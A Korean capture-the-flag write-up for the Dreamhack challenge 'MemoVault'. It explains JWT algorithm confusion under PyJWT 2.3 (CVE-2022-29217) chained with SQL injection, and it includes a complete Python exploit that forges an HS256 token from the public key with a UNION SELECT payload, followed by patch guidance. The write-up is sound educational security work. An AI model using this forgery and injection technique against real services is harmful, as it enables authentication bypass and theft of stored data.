# MemoVault

https://dreamhack.io/wargame/challenges/2398

## 문제 분석

`guest` 계정으로 로그인할 수 있는 메모 서비스에서, **JWT 서명 검증 우회**와 **SQL Injection**을 차례로 연결해 `flags` 테이블에 저장된 플래그를 읽어오는 문제입니다.

### 핵심 소스코드 (`app.py`)

먼저 `init()`은 Ed25519 키 쌍을 생성하고 공개키를 OpenSSH 형식으로 `static/ed25519_public.pub`에 저장합니다. Flask는 `static/` 디렉터리의 파일을 별도 인증 없이 그대로 외부에 제공하므로 누구나 공개키를 내려받을 수 있습니다.

```python
def init():
    os.makedirs("keys", exist_ok=True)
    os.makedirs("static", exist_ok=True)

    priv = ed25519.Ed25519PrivateKey.generate()
    # ... 개인키는 keys/ed25519_private.pem에 저장

    pub_ssh = priv.public_key().public_bytes(
        encoding=serialization.Encoding.OpenSSH,
        format=serialization.PublicFormat.OpenSSH,
    )

    with open("static/ed25519_public.pub", "wb") as f:
        f.write(pub_ssh)
```

다음으로 `_verify_and_decode_eddsa()`는 공개키 파일을 읽어 JWT 서명을 검증합니다. 함수 이름과 달리 허용 알고리즘으로 `jwt.algorithms.get_default_algorithms()`를 그대로 넘기는 것이 핵심 문제입니다.

```python
def _verify_and_decode_eddsa(token):
    if not token:
        raise InvalidTokenError("missing token")
    header_b64 = token.split('.')[0]
    padding = '=' * (-len(header_b64) % 4)
    header_bytes = base64.urlsafe_b64decode(header_b64 + padding)
    header = json.loads(header_bytes)
    alg = header.get("alg", "EdDSA")
    pubkey = read_key(PUBLIC_KEY_PATH)
    if isinstance(pubkey, bytes):
        pubkey = pubkey.decode("utf-8")
    return jwt.decode(token, key=pubkey, algorithms=jwt.algorithms.get_default_algorithms())
```

마지막으로 `/profile`은 검증을 통과한 JWT에서 `uid` 클레임을 꺼내 메모 목록을 조회합니다. `POST`(메모 생성·삭제) 요청은 파라미터 바인딩(`?`)을 사용하지만, `GET` 요청만 f-string으로 SQL 쿼리를 직접 조립합니다.

```python
@app.route("/profile", methods=["GET", "POST"])
def profile():
    try:
        claims = _verify_and_decode_eddsa(_get_token_from_request())
        uid = claims.get("uid")
        uname = claims.get("uname")
    except:
        return redirect(url_for("login"))

    # ... POST(create/delete)는 파라미터 바인딩(?) 사용

    cur.execute(f"SELECT id, content FROM notes WHERE owner_id = {uid} ORDER BY id DESC LIMIT 50")
    rows = cur.fetchall()
    conn.close()
    notes = [{"id": r[0], "content": r[1]} for r in rows]

    return render_template("profile.html", uname=uname, notes=notes)
```

### 정상 동작 흐름

1. 서버 기동 시 `init()`에서 Ed25519 키 쌍을 생성하고, 개인키는 `keys/ed25519_private.pem`, 공개키는 `static/ed25519_public.pub`에 저장합니다.
2. `/login`에서 아이디와 비밀번호가 일치하면 `uid`, `uname`, `iat`, `exp`를 담은 JWT를 `EdDSA`로 서명해 `token` 쿠키에 내려줍니다.
3. `/profile`은 `_get_token_from_request()`로 `token` 쿠키(또는 `Authorization: Bearer`)를 읽어 `_verify_and_decode_eddsa()`로 검증한 뒤, `uid`에 해당하는 메모를 조회해 `profile.html`에 렌더링합니다.

`guest` 계정으로 로그인했을 때 발급되는 JWT의 Header와 Payload는 다음과 같습니다.

```json
// Header
{
  "typ": "JWT",
  "alg": "EdDSA"
}

// Payload
{
  "uid": "1",
  "uname": "guest",
  "iat": 1797846988,
  "exp": 1797850588
}
```

`/static/ed25519_public.pub`에 접속하면 아래와 같은 OpenSSH 형식 공개키 문자열을 얻을 수 있습니다.

```text
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAr1FV5/y5c3IgsWvVPWm4AdVT9yGf6nicZ6xw8Pzlry
```

---

## 취약점 분석

<div class="diagram-container">
<svg role="img" aria-labelledby="memovault-flow-title memovault-flow-desc" viewBox="0 0 960 200" xmlns="http://www.w3.org/2000/svg">
  <title id="memovault-flow-title">MemoVault 취약점 연계 흐름</title>
  <desc id="memovault-flow-desc">공개키 획득 후 HS256 알고리즘 혼동으로 SQL Injection 페이로드가 담긴 JWT를 위조하고 profile 엔드포인트에서 flags 테이블 내용을 조회하는 흐름</desc>
  <defs>
    <marker id="arr-mv-muted" viewBox="0 0 10 7" refX="9" refY="3.5" markerWidth="7" markerHeight="5" orient="auto">
      <polygon points="0 0, 10 3.5, 0 7" fill="#4f5d75"/>
    </marker>
    <marker id="arr-mv-accent" viewBox="0 0 10 7" refX="9" refY="3.5" markerWidth="7" markerHeight="5" orient="auto">
      <polygon points="0 0, 10 3.5, 0 7" fill="#bf4520"/>
    </marker>
  </defs>

  <rect width="960" height="200" fill="#f5f5f5" rx="8"/>

  <line x1="220" y1="100" x2="264" y2="100" stroke="#4f5d75" stroke-width="1.5" marker-end="url(#arr-mv-muted)"/>
  <line x1="464" y1="100" x2="508" y2="100" stroke="#bf4520" stroke-width="1.75" marker-end="url(#arr-mv-accent)"/>
  <line x1="708" y1="100" x2="752" y2="100" stroke="#bf4520" stroke-width="1.75" marker-end="url(#arr-mv-accent)"/>

  <rect x="32" y="56" width="188" height="88" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1.25"/>
  <text x="126" y="88" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#2d3142">1. 공개키 획득</text>
  <text x="126" y="110" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">/static/ed25519_public.pub</text>
  <text x="126" y="128" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#4f5d75">ssh-ed25519 AAAA...</text>

  <rect x="264" y="56" width="200" height="88" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1.75"/>
  <text x="364" y="88" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#bf4520">2. JWT 위조 (HS256)</text>
  <text x="364" y="110" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#bf4520">alg=HS256, key=공개키</text>
  <text x="364" y="128" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#2d3142">uid에 UNION SELECT 삽입</text>

  <rect x="508" y="56" width="200" height="88" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1.75"/>
  <text x="608" y="88" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#bf4520">3. /profile 서명 통과</text>
  <text x="608" y="110" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#bf4520">PyJWT 2.3 (CVE-2022-29217)</text>
  <text x="608" y="128" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#2d3142">공개키를 HMAC 키로 수락</text>

  <rect x="752" y="56" width="176" height="88" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1.25"/>
  <text x="840" y="88" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#2d3142">4. 플래그 출력</text>
  <text x="840" y="110" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">f-string SQL Injection</text>
  <text x="840" y="128" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#4f5d75">notes 목록으로 FLAG 노출</text>
</svg>
</div>

### 1. JWT 알고리즘 혼동 (`EdDSA` → `HS256`, `CVE-2022-29217`)

먼저 JWT에서 비대칭키 알고리즘(`EdDSA`)과 대칭키 알고리즘(`HS256`)이 어떻게 다른지 정리해야 합니다.

| 구분 | 서명할 때 쓰는 키 | 검증할 때 쓰는 키 | 키 공개 여부 |
| :--- | :--- | :--- | :--- |
| **`EdDSA` (비대칭키)** | 개인키 (`ed25519_private.pem`) | 공개키 (`ed25519_public.pub`) | 공개키는 외부에 노출되어도 안전 |
| **`HS256` (대칭키)** | 비밀키 (Secret) | **같은 비밀키 (Secret)** | 절대 외부에 노출되면 안 됨 |

정상적인 `EdDSA` 환경에서는 서버만 개인키를 갖고 있으므로 공격자가 공개키를 알아도 토큰을 위조할 수 없습니다. 하지만 서버가 검증 시점에 **어떤 알고리즘을 허용할지 제한하지 않으면** 다음과 같은 순서로 검증이 뚫립니다.

1. `_verify_and_decode_eddsa()`는 `header.get("alg", "EdDSA")`로 토큰 헤더의 `alg`를 읽기만 할 뿐 검사하지 않고, `jwt.decode()`의 `algorithms` 인자에 `jwt.algorithms.get_default_algorithms()`를 넘깁니다. (사용되지 않는 `_verify_token()`도 동일합니다.)
2. `get_default_algorithms()`는 PyJWT가 지원하는 알고리즘 전체를 담은 딕셔너리이므로 대칭키 알고리즘인 `HS256`도 허용 목록에 들어갑니다.
3. 공격자가 토큰 헤더의 `alg`를 `HS256`으로 바꾸면, 서버는 `key` 인자로 넘겨받은 `pubkey`(OpenSSH 공개키 문자열)를 **HMAC-SHA256 비밀키**로 사용해 서명을 검증합니다.
4. 원래 `PyJWT`는 공개키가 HMAC 비밀키로 쓰이지 않도록 막는 블랙리스트(`HMACAlgorithm.prepare_key`)를 두고 있지만, 이 문제의 `PyJWT==2.3`에는 `'ssh-ed25519'` 접두사 검사가 빠져 있습니다(`PyJWT 2.4.0`에서 추가, `CVE-2022-29217`).

결과적으로 누구나 `/static/ed25519_public.pub`에서 읽을 수 있는 문자열이 그대로 HMAC 비밀키가 되므로, 원하는 `uid` 값을 넣은 JWT를 직접 만들어 서명할 수 있습니다.

### 2. `/profile` `GET` 쿼리의 SQL Injection

검증을 통과하면 `/profile`은 토큰의 `uid` 값을 그대로 f-string SQL 쿼리에 넣습니다.

```python
cur.execute(f"SELECT id, content FROM notes WHERE owner_id = {uid} ORDER BY id DESC LIMIT 50")
```

정상적으로는 서버가 서명한 정수형 `uid`만 들어가야 하지만, 위 취약점으로 JWT 위조가 가능해지면서 `uid` 값이 그대로 SQL Injection 진입점이 됩니다.

`uid` 자리에 `0 UNION SELECT id, value FROM flags --`를 넣으면 서버가 실제로 실행하는 SQL은 다음과 같이 바뀝니다.

```sql
SELECT id, content FROM notes WHERE owner_id = 0 UNION SELECT id, value FROM flags -- ORDER BY id DESC LIMIT 50
```

- `owner_id = 0`: 존재하지 않는 사용자 ID를 넣어 앞쪽 `notes` 조회 결과를 비웁니다.
- `UNION SELECT id, value FROM flags`: 앞 쿼리(`id, content`)와 컬럼 개수를 2개로 맞춰 `flags` 테이블의 `id`, `value`를 결과에 합칩니다.
- `--`: 뒤따르는 `ORDER BY id DESC LIMIT 50` 구문을 SQLite 주석으로 무시해 문법 오류를 피합니다.

조회된 두 번째 컬럼(`value`)은 템플릿의 `<div class="content">...</div>` 안에 메모 내용처럼 그대로 출력됩니다.

---

## 동작 검증 및 풀이

### 1. 페이로드 구성 요소

| 구성 요소 | 값 | 역할 |
| :--- | :--- | :--- |
| **JWT Header `alg`** | `HS256` | `get_default_algorithms()` 허용 범위를 이용해 비대칭(`EdDSA`) 검증을 대칭(`HS256`) 검증으로 전환합니다. |
| **서명 키 (HMAC Secret)** | `/static/ed25519_public.pub` 내용 | `PyJWT==2.3`이 `ssh-ed25519` 키를 거부하지 않으므로 공개키 바이트열을 그대로 HMAC-SHA256 비밀키로 사용합니다. |
| **JWT Payload `uid`** | `0 UNION SELECT id, value FROM flags --` | `UNION SELECT`로 `flags` 테이블의 `id`, `value`를 노트 목록(`<div class="content">`)으로 출력시킵니다. |

### 2. 익스플로잇 코드

`PyJWT>=2.4` 환경에서는 `ssh-ed25519` 공개키를 HMAC 키로 넘기면 라이브러리가 예외를 발생시킵니다. 그래서 아래 스크립트는 PyJWT를 쓰지 않고 Python 표준 라이브러리(`hmac`, `hashlib`, `base64`, `json`)만으로 JWT를 직접 조립합니다.

- `b64()`: JWT 규격에 맞게 패딩(`=`)을 제거한 Base64URL 문자열로 인코딩합니다.
- `forge()`: `alg: "HS256"` 헤더와 `uid` 페이로드를 인코딩한 뒤, 공개키 바이트열로 `HMAC-SHA256` 서명을 붙여 토큰을 만듭니다.
- `get()`: `/static/ed25519_public.pub`에서 공개키를 받아온 뒤, 위조한 토큰을 `token` 쿠키에 실어 `/profile` 응답 HTML에서 `<div class="content">` 값을 추출합니다.

```python
import base64
import hashlib
import hmac
import json
import re
import sys
import time
import urllib.request

BASE_URL = sys.argv[1].rstrip("/")
PAYLOAD_UID = "0 UNION SELECT id, value FROM flags --"


def b64(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def get(url, cookie=None):
    req = urllib.request.Request(url)
    if cookie:
        req.add_header("Cookie", cookie)
    with urllib.request.urlopen(req, timeout=30) as r:
        return r.read()


def forge(secret: bytes, uid: str) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    now = int(time.time())
    claims = {"uid": uid, "uname": "guest", "iat": now, "exp": now + 3600}
    signing_input = "{}.{}".format(
        b64(json.dumps(header, separators=(",", ":")).encode()),
        b64(json.dumps(claims, separators=(",", ":")).encode()),
    ).encode()
    sig = hmac.new(secret, signing_input, hashlib.sha256).digest()
    return signing_input.decode() + "." + b64(sig)


pub = get(BASE_URL + "/static/ed25519_public.pub")
print("[+] public key  :", pub.decode().strip()[:48], "... ({} bytes)".format(len(pub)))

token = forge(pub, PAYLOAD_UID)
print("[+] uid payload :", PAYLOAD_UID)
print("[+] forged JWT  :", token[:60] + "...")

html = get(BASE_URL + "/profile", cookie="token=" + token).decode("utf-8", "replace")
notes = re.findall(r'<div class="content">(.*?)</div>', html, re.S)
print("[+] notes       :", [n.strip() for n in notes])

flag = next((n.strip() for n in notes if "DH{" in n), None)
print("[+] FLAG        :", flag if flag else "(not found)")
```

---

## 패치 및 시큐어 코딩 대책

1. **JWT 검증 알고리즘 화이트리스트 고정**: `_verify_and_decode_eddsa()`(및 `_verify_token()`)에서 `jwt.algorithms.get_default_algorithms()` 대신 서버가 실제로 서명에 사용하는 알고리즘만 명시적으로 지정합니다.
   ```python
   return jwt.decode(token, key=pubkey, algorithms=["EdDSA"])
   ```
2. **PyJWT 버전 업그레이드**: `CVE-2022-29217` 패치가 반영된 `PyJWT 2.4.0` 이상으로 업그레이드해 OpenSSH(`ssh-ed25519`) 공개키가 HMAC 비밀키로 사용되지 않도록 차단합니다.
3. **파라미터 바인딩(Prepared Statement) 적용**: `/login`과 `/profile`의 `POST` 분기처럼 `GET` 조회 쿼리도 f-string 대신 플레이스홀더(`?`)로 바인딩합니다.
   ```python
   cur.execute(
       "SELECT id, content FROM notes WHERE owner_id = ? ORDER BY id DESC LIMIT 50",
       (uid,),
   )
   ```
4. **쿠키 보안 속성 설정**: `login()`에서 토큰 쿠키를 내려줄 때 `httponly=True`, HTTPS 환경에서는 `secure=True`로 설정해 스크립트 접근과 평문 전송 노출을 줄입니다.
